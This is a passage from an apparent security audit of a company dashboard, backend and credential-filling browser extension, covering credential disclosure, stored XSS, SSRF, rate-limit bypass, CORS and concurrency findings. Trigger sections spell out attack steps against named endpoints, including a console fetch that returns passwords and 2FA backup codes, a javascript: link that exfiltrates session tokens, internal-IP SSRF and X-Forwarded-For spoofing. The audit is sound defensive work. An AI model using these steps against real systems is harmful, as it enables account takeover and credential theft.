Correction from verification: Simplest non-breaking fix: drop the cookie and query fallbacks and require the rmw-token subprotocol. The SPA (api.js:1395) and the extension (background-main.js:2065) both already send it, so no Origin allowlist is needed. If you add an Origin check instead, it must allow the chrome-extension origin of the extension for /extension/session/presence. If the SEC-008 fix removes the JS token from the SPA, switch to a one-time WS ticket in the same change.

**Verify:** From a foreign-origin page open the socket with the cookie and expect close 1008; curl -X POST -H "Origin: https://evil.example" /api/tasks/1/actions/mark-seen and expect 403.

**Adversarial check:** confirmed — notifications_ws: _extract_websocket_session_token (tasks_router.py:345-361) falls back to websocket.cookies[session_id] and query params, and there is no Origin check. CORSMiddleware does not cover WebSocket upgrades. render.yaml sets COOKIE_SAMESITE=none, so Chrome attaches the cookie to a cross-site WS handshake. Google abandoned third-party-cookie deprecation, and Chrome by default still send…

---

#### SEC-003 · Dashboard-only launch gating is client-side only: /extension/credential returns decrypted password and all 2FA backup codes without a launch ticket
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-602  
**Where:** `browser-extension/tool-hub-autologin-updater-test/background-main.js:1900` — Extension Background & Credentials (frontend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/it_tools_router.py:3124-3131 (ticket checked only if payload.extension_ticket)`, `backend/routers/it_tools_router.py:3175-3182 (password + backupCodes in response)`, `browser-extension/tool-hub-autologin-updater-test/content-google.js:2233-2246 (backup codes consumed client-side)`, `backend/routers/it_tools_router.py:3124`, `backend/routers/it_tools_router.py:3139`, `backend/routers/direct_signin_router.py:5`

**Evidence**
```js
// background-main.js
if (!extensionTicket) { throw new Error('Open this tool from the dashboard first.'); }
// backend it_tools_router.py
if payload.extension_ticket:
    ticket_payload = _decode_ticket(payload.extension_ticket)
...
"password": password or None, "backupCodes": _decode_backup_codes(credential),
```
**Trigger:** Logged-in staff member (or anyone holding a token stolen via SEC-X01/X02) runs from the dashboard console: fetch('/api/it-tools/extension/credential',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json'},body:JSON.stringify({tool_slug:'chatgpt',hostname:'chatgpt.com'})}) with no extension_ticket and receives loginIdentifier, password and every backup code.

**Impact:** The extension's DIRECT_TICKET_ONLY_TOOLS / single-use ticket / continuation-limit controls and the 'credentials never shown to users' model are bypassable; all Google 2FA backup codes are handed out on every reveal, allowing permanent takeover of shared company accounts. Turns any session-token leak into full credential disclosure.

**Fix:** Backend: make extension_ticket mandatory and single-use (store jti, reject replays) for /extension/credential, /otp, /totp, /auth-link; return only ONE backup code (next unused, then mark used) and only when the client reports the backup-code screen. Extension: keep the client checks as UX only.

Correction from verification: Making the ticket mandatory is necessary but not sufficient, because the user can mint tickets from /tools/{id}/launch in the SPA. Bind extension tickets to the extension: issue them only to a request carrying an extension-held install secret, or deliver them via chrome.runtime messaging instead of the SPA JSON. Require single use via a DB/Redis jti, not the per-process dict (ARCH-006). background-main.js:1900 already throws without a ticket, so the change is non-breaking for the extension.

**Verify:** Backend test: POST /api/it-tools/extension/credential without extension_ticket -> 400/403; same ticket twice -> 403; response contains at most one backup code.

**Adversarial check:** confirmed — it_tools_router.py:3124 validates the ticket only if payload.extension_ticket is present. /extension/credential returns loginIdentifier, password and every backup code (:3175-3182) to any assigned user with workplace access. /totp, /otp and /auth-link do require a ticket, but any assigned user can mint one via POST /tools/{id}/launch (the response carries extensionTicket), so the ticket is only a…

**Merged duplicates:** SEC-024 (security-A): Launch-ticket gate and single-seat lock enforced only in the extension; /extension/credential ser…

---

#### SEC-015 · Stored URLs rendered as href / window.location target without scheme check (javascript: links -> stored XSS)
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-79  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/claude-capture/ClaudeConversationDetailDrawer.jsx:32` — Workspace Tools Launcher (frontend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/providers/claude/normalization.py:270`, `backend/providers/conversation_links.py:34`, `backend/routers/tasks_router.py:855-856`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/CompanyMemberPreview.jsx:497-503`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:4508`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:4526`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/grammarly-docs-capture/GrammarlyDocsSessionDet…`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/figma-capture/FigmaUsageDashboard.jsx:126`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/heygen-capture/GenerationDetailPanel.jsx:128`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/freepik-capture/GenerationDetailPanel.jsx:133`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/chatgpt-capture/ConversationInsightsPanel.jsx:…`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/inbox/InboxCard.jsx:427` (+22 more in findings.json)

**Evidence**
```jsx
<a href={href} target="_blank" rel="noreferrer noopener">{value}</a>   // href = header.conversationUrl
# backend claude normalization: record.conversation_url = chat_web_url(...) or payload["url"]   (raw fallback)
# tasks_router: normalize_task_links -> [str(x).strip() for x in links]   (no scheme check; LinkArea.jsx validates only client-side)
```
**Trigger:** An authenticated user POSTs a task whose links array holds a javascript: URL that sends localStorage.rmw_session_token_v1 to an attacker host, straight to the API and skipping the LinkArea.jsx validation, or sends a capture payload whose url is not a claude.ai URL. The assignee or admin clicks Open in InboxCard, CompanyMemberPreview or the capture drawer. React 18 only warns about javascript: URLs; it does not block them. For capture outputs, OpenOutputPage navigates to the stored URL with no click at all.

**Impact:** The rule that user-supplied URLs are http(s) only is enforced in just one client form. The script runs on the dashboard origin and, combined with SEC-F01, steals the victim's (possibly an admin's) 30-day session token.

**Fix:** Add a shared helper utils/safeUrl.js named safeHref that parses with new URL(u, window.location.origin) and returns the href only when the protocol is http: or https:, otherwise undefined. Use it for every dynamic href and before window.location.replace. On the server, reject non-http(s) URLs in normalize_task_links and _normalize_result_links, and drop the raw payload url fallback in the Claude normalization. Turn on the ESLint rule react/jsx-no-script-url and add a grep check in CI.

Correction from verification: Highest priority is OpenOutputPage: accept data.url only if new URL(data.url).protocol is http: or https:. On the server, filter resolve_output_url output to http(s). Then apply safeHref across the anchor sinks.

**Verify:** Unit test: safeHref of a javascript: URL returns undefined. API test: POST /api/tasks with a javascript: link returns 422. In the browser, a seeded record with a javascript: url renders a link with no href.

**Adversarial check:** confirmed — Raised to confirmed via the no-click path. HeyGen capture payload videoUrl is stored verbatim (heygen/normalization.py:369, _s() has no scheme check). A javascript: URL fails the mirror fetch (httpx UnsupportedProtocol, status failed), so resolve_output_url (utils/credit_report/facts.py:1213-1216) returns the raw video_url. GET /api/credit-report/output/heygen/ID needs only require_user. OpenOutp…

**Merged duplicates:** SEC-011 (frontend-B): Stored XSS via javascript: output URL in /open-output trampoline (and assistant/preview links); SEC-036 (security-C): Task links and attachment URLs accept any scheme server-side and are rendered as <a href> (React…; SEC-037 (frontend-B): Task and result links rendered as raw href; javascript: links accepted by the API

---

#### SEC-028 · SSRF in background asset mirrors: any URL from a captured payload is fetched server-side with no host allowlist, followed redirects and no size limit _(verifier changed severity from medium)_
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-918  
**Where:** `backend/providers/freepik/asset_mirror.py:119` — Provider Capture APIs (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/providers/freepik/asset_mirror.py:210`, `backend/providers/heygen/asset_mirror.py:120`, `backend/providers/flow/asset_mirror.py:101`, `backend/providers/elevenlabs/asset_mirror.py:117`, `backend/providers/freepik/normalization.py:175`

**Evidence**
```python
with httpx.Client(follow_redirects=True) as http_client:
...
    response = http_client.get(source_url, timeout=FETCH_TIMEOUT_SECONDS)
    response.raise_for_status()
    r2_storage.put_object(key, response.content, content_type=content_type, client=r2_client)
```
**Trigger:** An employee with a valid usage ticket (or anyone with a leaked 24 h ticket) POSTs /api/providers/freepik/capture/events with creation.metadata.mediaCollection[0].url = http://10.0.0.5:6379/ or a redirector to an internal host. The next mirror sweep fetches it, stores the response in R2, and saves the error text to asset_mirror_error.

**Impact:** The backend sends requests to internal or private-network addresses from its own network position. The response body is kept as the generation asset and can be viewed in the admin Capture Center, and reading response.content with no cap allows memory exhaustion. providers/chatgpt/media.py already uses a host allowlist (SERVER_FETCHABLE_MEDIA_HOSTS), so the other mirrors are inconsistent with it.

**Fix:** Add a shared safe_fetch(url, allowed_hosts, max_bytes) helper: https only, hostname in a per-provider CDN allowlist, resolve DNS and reject private, loopback and link-local IPs, follow_redirects=False (or re-validate every hop), and stream with a byte cap. Use it in all four asset_mirror.py files.

Correction from verification: Before the fetch, require https and a per-provider CDN host allowlist, resolve the host and reject private, link-local and loopback addresses, and disable redirects or re-validate each hop.

Correction from verification: Reuse output_media._public_host and its redirect loop (or a shared safe_fetch), and pin the resolved IP to stop DNS rebinding.

**Verify:** Unit test: _mirror_one_asset with http://127.0.0.1/ and with a 302 to 169.254.169.254 is rejected without a network call; an allowed CDN host still mirrors.

**Adversarial check:** confirmed — freepik asset_mirror.py:118-129 fetches any captured URL with follow_redirects=True (210), stores the body in R2, and the dashboard serves it back, so this is SSRF with full read-back. utils/credit_report/output_media.py:86-123 already has a _public_host check and a manual redirect loop that the mirrors do not use. Agrees with the current high.

---

#### BUG-003 · 23 async def task handlers run synchronous SQLAlchemy work on the event loop
**Severity:** high · **Confidence:** confirmed · **Category:** performance · **CWE:** CWE-400  
**Where:** `backend/routers/tasks_router.py:3991` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/tasks_router.py:5788 mark_task_seen`, `backend/routers/tasks_router.py:5949 assign_task_members`, `backend/routers/tasks_router.py:6071 submit_task`, `backend/routers/tasks_router.py:6262 start_task_work`, `backend/routers/tasks_router.py:6340 approve_task`, `backend/routers/tasks_router.py:6901 forward_task`, `backend/routers/tasks_router.py:7012 revoke_task`, `backend/routers/tasks_router.py:7101 hold_task`, `backend/routers/tasks_router.py:7261 edit_task_details`, `backend/routers/tasks_router.py:7713 edit_task_result`, `backend/routers/tasks_router.py:4926-5010 stage endpoints`, `backend/routers/it_tools_router.py:4366` (+7 more in findings.json)

**Evidence**
```python
async def create_task(task_data, db: Session = Depends(get_operational_db), ...):
    existing = db.query(Task).filter(...).first()   # sync I/O on loop
    db.commit()
    await invalidate_task_lane_b_cache()
    db.refresh(new_task)   # fresh checkout on the loop after commit
```
**Trigger:** Any task create/submit/approve/open (mark-seen runs on every task open). Each handler issues 10-50 blocking round-trips to hosted Postgres; post-commit reads (db.refresh, serialize_task) need a new connection checkout on the loop thread, which blocks up to DB_POOL_TIMEOUT (5s) or the NullPool limiter's semaphore.acquire(timeout=5) when busy.

**Impact:** Invariant 'the event loop never blocks' is broken on the hottest write paths: websockets, health checks, cache reads and dependency teardown in the worker all stall. Sync handlers return their connection only when the loop schedules their dependency exit, so a pool wait on the loop holds up the releases it waits for - brief saturation becomes 5s worker-wide freezes then SQLAlchemyPoolTimeout/ConnectionPoolSaturatedError 503s (the incidents main.py's 503 handlers were added for). Sync create_notification calls from threadpool handlers also wait up to 5s each on result_future while the loop is blocked.

**Fix:** Make these handlers plain def (threadpool) and invalidate cache via anyio.from_thread.run(invalidate_task_lane_b_cache) or BackgroundTasks; or keep async and wrap the DB body in await run_in_threadpool(_approve_task_sync, ...). Systemic: a test that fails if any async def route takes a Session dependency.

Correction from verification: Converting to plain def is safe only if the awaits inside these handlers (invalidate_task_lane_b_cache, notification enqueue) are moved to anyio.from_thread.run or BackgroundTasks. Check each handler for other awaits before flipping it.

**Verify:** Load test 20 concurrent POST /api/tasks/{id}/actions/approve while polling /api/health every 100ms: health latency spikes to seconds before, flat after. Plus the route-signature test.

**Adversarial check:** confirmed — 23 async def handlers in tasks_router.py, registered via add_api_route in routers/tasks/*.py (e.g. task_core_router.py:12 create, inbox_router.py:9 mark-seen, tracking_router.py:12 approve), run SQLAlchemy queries and commits directly on the event loop. mark-seen runs on every task open. This is the hot path, so high stands.

**Merged duplicates:** CHK-004 (architect): Async OTP and ingest endpoints run sync SQLAlchemy queries on the event loop, so a pool wait freez…

---

#### LEAK-002 · Asset mirror sweeps load whole provider videos into memory (response.content) with no size cap, inside the web process
**Severity:** high · **Confidence:** confirmed · **Category:** leak-resource · **CWE:** CWE-400  
**Where:** `backend/providers/heygen/asset_mirror.py:129` — Provider Capture APIs (backend) · **Exposure:** internal · **Effort:** M
**Also at:** `backend/providers/heygen/asset_mirror.py:120-129`, `backend/providers/freepik/asset_mirror.py:119-128`, `backend/providers/elevenlabs/asset_mirror.py:117-126`, `backend/providers/flow/asset_mirror.py:101-118`, `backend/utils/r2_storage.py:109 (put_fileobj streaming helper unused)`

**Evidence**
```python
response = http_client.get(source_url, timeout=FETCH_TIMEOUT_SECONDS)
response.raise_for_status()
r2_storage.put_object(key, response.content, content_type=content_type, client=r2_client)
```
**Trigger:** A pending HeyGen or Freepik video of a few hundred MB: the clip is buffered in full, and boto3 holds another copy during upload. Four provider sweeps run in parallel threads in the API process (and overlap, see REL-B02). follow_redirects=True and no length check.

**Impact:** Unbounded memory per row on a background path that shares the web worker's memory. Peak is about 2 to 3 times the largest clip per sweep, enough to OOM-kill the API on a small instance.

**Fix:** One shared helper: http_client.stream('GET', ...); reject when Content-Length > MAX_MIRROR_BYTES; copy iter_bytes into a SpooledTemporaryFile, aborting past the cap; r2_storage.put_fileobj.

Correction from verification: Combine with the SSRF fix (SEC-028): validate https and the provider host allowlist before fetching, then stream with a cap.

**Verify:** Serve 500 MB from a local server: tracemalloc peak < 50 MB, and the row is marked failed 'too large' when over the cap.

**Adversarial check:** confirmed — heygen/asset_mirror.py:120-129 (and its freepik, elevenlabs and flow siblings) call http_client.get(...).content with follow_redirects=True and no Content-Length or byte cap. The httpx timeout=20 is per-read, not a total timeout, so slow large downloads continue. The source URLs (video_url etc.) come straight from authenticated extension capture payloads (heygen/normalization.py:369, _s() does no…

---

#### ARCH-002 · Background sweeps have no claim/lease: with 2 uvicorn workers every outbox row, report schedule and asset mirror runs twice
**Severity:** high · **Confidence:** confirmed · **Category:** architecture · **CWE:** CWE-362  
**Where:** `backend/routers/report_distribution_router.py:231` — App Core & Background Jobs (backend) · **Exposure:** internal · **Effort:** M
**Also at:** `backend/services/notification_outbox_service.py:47`, `backend/providers/freepik/asset_mirror.py:195`, `backend/providers/heygen/asset_mirror.py:191`, `backend/providers/flow/asset_mirror.py:174`, `backend/providers/elevenlabs/asset_mirror.py:195`, `backend/main.py:675`, `backend/main.py:683`, `backend/main.py:687`, `backend/ecosystem.config.cjs:15`, `backend/routers/report_distribution_router.py:231-246 (no claim; next_run_at committed only after export+email)`, `backend/services/notification_outbox_service.py:47-56 (no FOR UPDATE SKIP LOCKED)`, `backend/main.py:687-728 asset mirrors` (+2 more in findings.json)

**Evidence**
```python
due = db.query(ReportSchedule).filter(ReportSchedule.active.is_(True), ReportSchedule.next_run_at <= now).limit(limit).all()
# outbox: db.query(NotificationOutbox).filter(status == 'pending', next_attempt_at <= now)...all()  (no FOR UPDATE SKIP LOCKED)
# ecosystem.config.cjs: '--workers', process.env.WEB_CONCURRENCY || '2'
```
**Trigger:** Production runs 2 workers (PM2 ecosystem.config.cjs). Both lifespans start at the same moment, so their sleep(300)/sleep(30) loops are aligned; both SELECT the same due schedule / pending outbox rows / 25 newest pending mirror rows before either commits.

**Impact:** Invariant 'each scheduled report is emailed once / each notification pushed once / each asset fetched once' is violated. Recipients get duplicate report emails (next_run_at is only advanced after the PDF build + up-to-30s SMTP send), users get 2 web pushes per outbox row, and mirror sweeps double the CDN request rate (the Freepik module documents being rate-limited into 403s at ~1500 requests/3 min) and write two R2 objects per asset (uuid keys, one orphaned). Telegram alerts and sheets poll already use a lease, so the pattern is inconsistent rather than unknown.

**Fix:** Claim rows atomically before doing work: UPDATE report_schedules SET next_run_at=:next WHERE id IN (SELECT id FROM report_schedules WHERE active AND next_run_at<=now() FOR UPDATE SKIP LOCKED LIMIT 50) RETURNING id; same for notification_outbox (pending->dispatching) and asset mirrors (pending->in_progress with attempted_at, reclaimed after N minutes). Systemic: one run_singleton(job_name) helper using pg_try_advisory_lock(hashtext(job_name)) around every lifespan sweep, or move sweeps to a single worker process (ARCH-02).

Correction from verification: For report schedules, advance next_run_at in the claiming UPDATE (at-most-once) before building the PDF, not after. Otherwise a crash mid-send re-sends forever. For the outbox, claim with UPDATE ... SET status=dispatching WHERE id IN (SELECT ... FOR UPDATE SKIP LOCKED) RETURNING *. pg_try_advisory_lock per sweep is the smallest systemic fix and needs no schema change.

**Verify:** Start 2 workers locally against a test DB, create a schedule due now with a fake SMTP sink; assert exactly 1 message. Unit test: call process_due_schedules from two threads behind a barrier; assert one send.

**Adversarial check:** confirmed — process_due_schedules (report_distribution_router.py:231-246) and dispatch_notification_outbox_batch (notification_outbox_service.py:47-56) are plain SELECTs with no FOR UPDATE SKIP LOCKED, status claim or lease. Only sheets poll and telegram alerts use poll_lease_until. With uvicorn --workers 2 (ecosystem.config.cjs:15; uvicorn also reads WEB_CONCURRENCY on Render) both lifespans start together…

**Merged duplicates:** REL-002 (bugs-A): Lifespan sweeps run in every uvicorn worker; report schedules and notification outbox have no lease,…

---

### Medium (45)

#### SEC-018 · Login and forgot-password rate limits bypassed by spoofing X-Forwarded-For
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-307  
**Where:** `backend/routers/auth_router.py:157` — Auth & Sessions (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/routers/auth_router.py:162`, `backend/routers/auth_router.py:169`

**Evidence**
```python
def _request_ip(request: Request) -> str:
    forwarded_for = (request.headers.get("x-forwarded-for") or "").split(",")[0].strip()
    return forwarded_for or (request.client.host ...)
...
raw_key = f"{_request_ip(request)}:{normalized}"
```
**Trigger:** The attacker sends POST /api/auth/login for victim@company with a fresh random X-Forwarded-For value (1.2.3.N) on each attempt. The left-most XFF value is client-supplied (proxies append to it), so every attempt gets a new rate-limit key and the 5/60s limit never triggers. The limiter is also keyed per IP+email, so password spraying across many emails is never limited.

**Impact:** Unlimited online password guessing against any employee (emails are public via SEC-A04). A compromised account gives access to its assigned decrypted tool credentials. Forgot-password mail can also be flooded.

**Fix:** Derive the client IP from the trusted proxy hop (Render/Cloudflare: use CF-Connecting-IP, or the right-most untrusted XFF entry through uvicorn --proxy-headers --forwarded-allow-ips). Add a second limit keyed only on the email (for example 20 failures per hour) and a global per-IP limit.

Correction from verification: On Render, use the right-most XFF hop, which Render appends. Do not rely on uvicorn --proxy-headers with forwarded-allow-ips set to *: that trusts the same spoofable header. Behind nginx (PM2 deployment), have nginx set X-Real-IP from the remote address and read only that.

**Verify:** Script 10 logins with rotating X-Forwarded-For for one email -> expect 429 after the limit.

**Adversarial check:** confirmed — auth_router.py:157-159 keys on the left-most X-Forwarded-For value, which the client controls. The login key (164) and the forgot-password key (171) both use it.

---

#### SEC-035 · /api/tasks/reference-suggestions cached with vary_by_user=False: cache hits skip the in-body auth check and serve company project data to unauthenticated callers
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-524  
**Where:** `backend/routers/tasks_router.py:5561` — Tasks API (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/utils/cache.py:173`, `backend/routers/tasks/task_core_router.py:10`, `backend/utils/cache.py:178-184 cache hit returns before the handler body`, `backend/routers/tasks_router.py:1764-1777 (same pitfall documented and fixed for the asset endpoints)`

**Evidence**
```python
@cache_response(ttl=180, vary_by_user=False, namespace="tasks_reference_suggestions")
def get_task_reference_suggestions(..., current_user: User = Depends(get_current_user_from_session)):
    if not current_user:
        raise HTTPException(status_code=401, ...)
```
**Trigger:** With REDIS_URL configured: any employee opens the create-task form (warms the key); within 180 s an unauthenticated curl /api/tasks/reference-suggestions (same limit param) gets the cached JSON, because get_current_user_from_session returns None instead of raising and the wrapper returns cached data before the body runs. The require_rmw_data_access docstring describes this exact pitfall; this route was missed.

**Impact:** Breaks the invariant: every /api/tasks route requires a session. Leaks up to 500 task numbers, project IDs and project/customer names across all departments to the internet.

**Fix:** Make auth a raising dependency (Depends(get_current_user) or a require_session dependency) so it runs before the cache wrapper. Systemic: make get_current_user_from_session raise 401, or have cache_response refuse endpoints whose auth can return None.

**Verify:** With Redis on: call as a logged-in user, then without cookies; expect 401.

**Adversarial check:** confirmed — cache.py:173-184 returns the cached value before the handler body runs, and get_current_user_from_session (tasks_router.py:1750-1761) returns None instead of raising. Requires Redis to be configured.

**Merged duplicates:** BUG-019 (bugs-A): Reference-suggestions cache is shared across users and checks auth inside the body, so cache hits ser…

---

#### SEC-016 · Production CORS allowlist with credentials includes the http:// dashboard origin, localhost and a LAN IP
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-942  
**Where:** `backend/main.py:117` — App Core & Background Jobs (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/main.py:148`, `backend/main.py:777`, `backend/main.py:796`

**Evidence**
```python
defaults = [ ..., "http://localhost:3000", "http://localhost:5173", "http://127.0.0.1:5173",
    "http://192.168.1.15:5173", ..., "http://dashboard.ritzmediaworld.in"]
...
allow_credentials=True
```
**Trigger:** A network attacker (cafe Wi-Fi) answers a plain-HTTP request to http://dashboard.ritzmediaworld.in with their own page, which runs fetch("https://dashboard.ritzmediaworld.in/api/auth/me",{credentials:"include"}). The origin is allowlisted and the SameSite=None cookie is sent, so the attacker reads the response. Same for any process serving localhost:5173 or whoever holds 192.168.1.15 on the office LAN. CORS_ALLOW_RENDER_PREVIEWS widens this to every *.onrender.com app.

**Impact:** Breaks the invariant: only the production HTTPS SPA may read credentialed API responses. Full read of victim data incl. tasks, DMs and tool-vault endpoints.

**Fix:** Build defaults per environment: in production only https://dashboard.ritzmediaworld.in (+ FRONTEND_URL), never http:// or dev origins; remove the onrender wildcard option; add HSTS at nginx.

Correction from verification: Same root cause as SEC-001 and SEC-004: also drop the http:// and dev hosts from the extension content-dashboard matches.

**Verify:** curl -I -H "Origin: http://dashboard.ritzmediaworld.in" /api/auth/me in prod and expect no Access-Control-Allow-Origin.

**Adversarial check:** confirmed — main.py:117-125 defaults include http://dashboard.ritzmediaworld.in, localhost and 192.168.1.15, with allow_credentials=True (main.py:774-778), and the error middleware re-adds ACAO for the same list. COOKIE_SAMESITE=none, so the Secure cookie is sent from a page on the http origin.

---

#### BUG-006 · Password-reset link is dead: /reset-password route is not registered
**Severity:** medium · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-440  
**Where:** `my-dashboard/src/App.jsx:42` — Frontend Auth & API Client (frontend) · **Exposure:** public · **Effort:** S
**Also at:** `my-dashboard/src/components/auth/ResetPassword.jsx:13-14`, `backend/routers/auth_router.py:436`, `my-dashboard/src/services/api.js:423`

**Evidence**
```jsx
<Route path="/login" element={<Login />} />
<Route path="/register" element={<Register />} />
<Route path="/forgot-password" element={<ForgotPassword />} />
...
<Route path="*" element={<Navigate to="/dashboard" replace />} />
```
**Trigger:** A user requests a reset at /forgot-password and opens the emailed FRONTEND/reset-password?token=... link. The catch-all route redirects to /dashboard, then ProtectedRoute redirects to /login. The token is dropped, and ResetPassword.jsx (never imported anywhere) never renders.

**Impact:** Self-service password recovery never works. Every reset becomes an admin ticket, and users keep requesting new reset emails.

**Fix:** Import ResetPassword in App.jsx and add <Route path="/reset-password" element={<ResetPassword />} /> next to /forgot-password (check whether it is a named or default export).

Correction from verification: Also: when FRONTEND_URL is unset, auth_router.py:438 falls back to http://localhost:5173 even in production. Raise instead.

**Verify:** Playwright: visit /reset-password?token=abc -> the reset form renders and the URL keeps the token; submitting a valid token returns 200 and redirects to /login.

**Adversarial check:** confirmed — App.jsx has no /reset-password route, ResetPassword.jsx is never imported, and the backend emails FRONTEND_URL/reset-password?token= links (auth_router.py:436).

---

#### LEAK-001 · NullPool connection limiter releases a slot it never acquired on every saturation, so the cap ratchets upward _(verifier changed severity from high)_
**Severity:** medium · **Confidence:** confirmed · **Category:** leak-resource · **CWE:** CWE-772  
**Where:** `backend/database_config.py:284` — Data Layer & Migrations (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/database_config.py:292-294`, `backend/venv/Lib/site-packages/sqlalchemy/pool/base.py:1453-1460 (_checkin_failed after checkout listener raises)`, `backend/venv/Lib/site-packages/sqlalchemy/pool/base.py:764-797 (checkin dispatches the checkin event)`

**Evidence**
```python
@event.listens_for(engine, "checkout")
def _acquire_slot(...):
    if not semaphore.acquire(timeout=timeout_seconds):
        raise ConnectionPoolSaturatedError(...)
@event.listens_for(engine, "checkin")
def _release_slot(...):
    semaphore.release()
```
**Trigger:** Supabase-pooler (NullPool) path; a burst exceeds DB_POOL_SIZE+DB_MAX_OVERFLOW (default 1+0, .env.example 2+0) for >5s. The checkout listener raises; SQLAlchemy 2.1.9 calls rec._checkin_failed() -> checkin() -> dispatch.checkin -> semaphore.release() although acquire failed. threading.Semaphore (not Bounded) accepts the extra release.

**Impact:** Invariant 'at most N real connections to the pooler' decays under exactly the load it exists for: after K saturation events the ceiling is N+K until restart, so the pooler limit is hit again and login fails. Also the semaphore wait happens after NullPool has already opened the real connection, so every waiter holds a live pooler connection for up to 5s anyway.

**Fix:** Track ownership: in _acquire_slot set connection_record.info['slot']=True after a successful acquire; in _release_slot release only if connection_record.info.pop('slot', False). Use threading.BoundedSemaphore so an unmatched release raises in tests. Better: bound before connecting (custom creator/Pool subclass) or use QueuePool(pool_size=N, max_overflow=0, pool_recycle short).

Correction from verification: Fix is correct. Set connection_record.info[rmw_slot]=True after acquire and release only on info.pop(rmw_slot, False). BoundedSemaphore alone would turn the bug into a ValueError inside checkin, so do both. Add a unit test: force saturation once, then assert the semaphore value equals max_concurrent.

**Verify:** Unit test: limiter max=1, hold one connection, attempt a second (expect ConnectionPoolSaturatedError), release the first, then open two concurrently - the second must still block. Today both succeed.

**Adversarial check:** downgraded — The mechanism is real. ConnectionPoolSaturatedError (a RuntimeError) raised in the checkout listener lands in the outer except BaseException of _ConnectionFairy._checkout (sqlalchemy 2.1.9 pool/base.py:1453-1460). That calls rec._checkin_failed(_fairy_was_created=True); fairy_ref is already set (:745), so checkin() dispatches the checkin event (:794-795) and threading.Semaphore.release() runs wit…

---

#### SEC-004 · Plain-HTTP dashboard variants, localhost (any port) and 192.168.x.x are trusted as the dashboard; session token is sent over cleartext HTTP / to any local server _(verifier changed severity from high)_
**Severity:** medium · **Confidence:** likely · **Category:** security · **CWE:** CWE-319  
**Where:** `browser-extension/tool-hub-autologin-updater-test/content-dashboard.js:244` — Extension Background & Credentials (frontend) · **Exposure:** public · **Effort:** S
**Also at:** `browser-extension/tool-hub-autologin-updater-test/manifest.json:26-38,106-117`, `browser-extension/tool-hub-autologin-updater-test/content-dashboard.js:12-30`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:14-20,552`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:1930-1933 (X-Session-Id on every API call)`

**Evidence**
```js
function resolveApiBaseFromDashboard() {
  const { protocol, hostname } = window.location;
  if (hostname === 'localhost' || hostname === '127.0.0.1') return protocol + '//' + hostname + ':8000';
  return protocol + '//' + hostname;
}
// manifest matches: http://dashboard.ritzmediaworld.in/*, http://*.ritzmediaworld.in/*, http://localhost/*, http://192.168.1.15/*
```
**Trigger:** (a) On hotel/cafe Wi-Fi an attacker rewrites any plain-http navigation to http://dashboard.ritzmediaworld.in/ (works unless the domain is HSTS-preloaded) or hosts http://192.168.1.15/ on that LAN and redirects to it; the content script runs, syncs apiBase=http://..., the background reads the secure session_id cookie via the https DEFAULT_API_BASE candidate and then sends it in X-Session-Id over cleartext HTTP. (b) Any local dev server or malicious npm script serving a page on http://localhost on any port gets the same trust, and API calls go to http://localhost:8000.

**Impact:** Session token (and through it decrypted tool credentials) exposed to a network-adjacent attacker or any local process. Violates 'token only travels over TLS to the company origin'.

**Fix:** Remove all http:// origins, localhost, 127.0.0.1 and 192.168.* from the production manifest and allowlists (exact-origin Set from SEC-X01). Reject non-https apiBase in normalizeApiBase. Keep a separate dev manifest/build for local work.

**Verify:** Grep the packed manifest for 'http://' and 'localhost' (expect none). Unit test normalizeApiBase('http://dashboard.ritzmediaworld.in') returns '' and syncAuthContext ignores it.

**Adversarial check:** downgraded — The code path is real: http:// matches in the manifest, normalizeApiBase accepts http, and the https DEFAULT_API_BASE cookie candidate yields the Secure cookie, which is then sent over cleartext. But it needs a network-position attacker (MITM of a plain-http navigation, defeated if HSTS is served or preloaded) or a LAN host at exactly 192.168.1.15 (the content-script match is limited to that IP),…

---

#### REL-003 · /api/health returns 503 for optional Redis, the archive DB or a saturated limiter, so Render restarts the API under load
**Severity:** medium · **Confidence:** likely · **Category:** reliability · **CWE:** CWE-703  
**Where:** `backend/main.py:1070` — App Core & Background Jobs (backend) · **Exposure:** public · **Effort:** S
**Also at:** `render.yaml:8 healthCheckPath: /api/health`, `backend/main.py:1037-1043 health ping takes a limiter slot`

**Evidence**
```python
overall_status = ("healthy" if (op_status == "healthy" and ar_status == "healthy"
    and redis_healthy and dispatcher_healthy) else "degraded")
if overall_status != "healthy":
    return JSONResponse(status_code=503, content=payload)
```
**Trigger:** REDIS_URL is configured and Redis blips, or the DB limiter is saturated at peak so the health ping waits 5s and reports unhealthy. Render's health check sees 503 and restarts or deroutes the instance.

**Impact:** An optional cache outage or a traffic peak triggers restarts, which drop all websockets and in-memory queues and make the overload worse.

**Fix:** Split liveness (/api/health/live returns 200 if the process responds) from readiness/diagnostics; point render.yaml at liveness; report Redis/archive as degraded with HTTP 200.

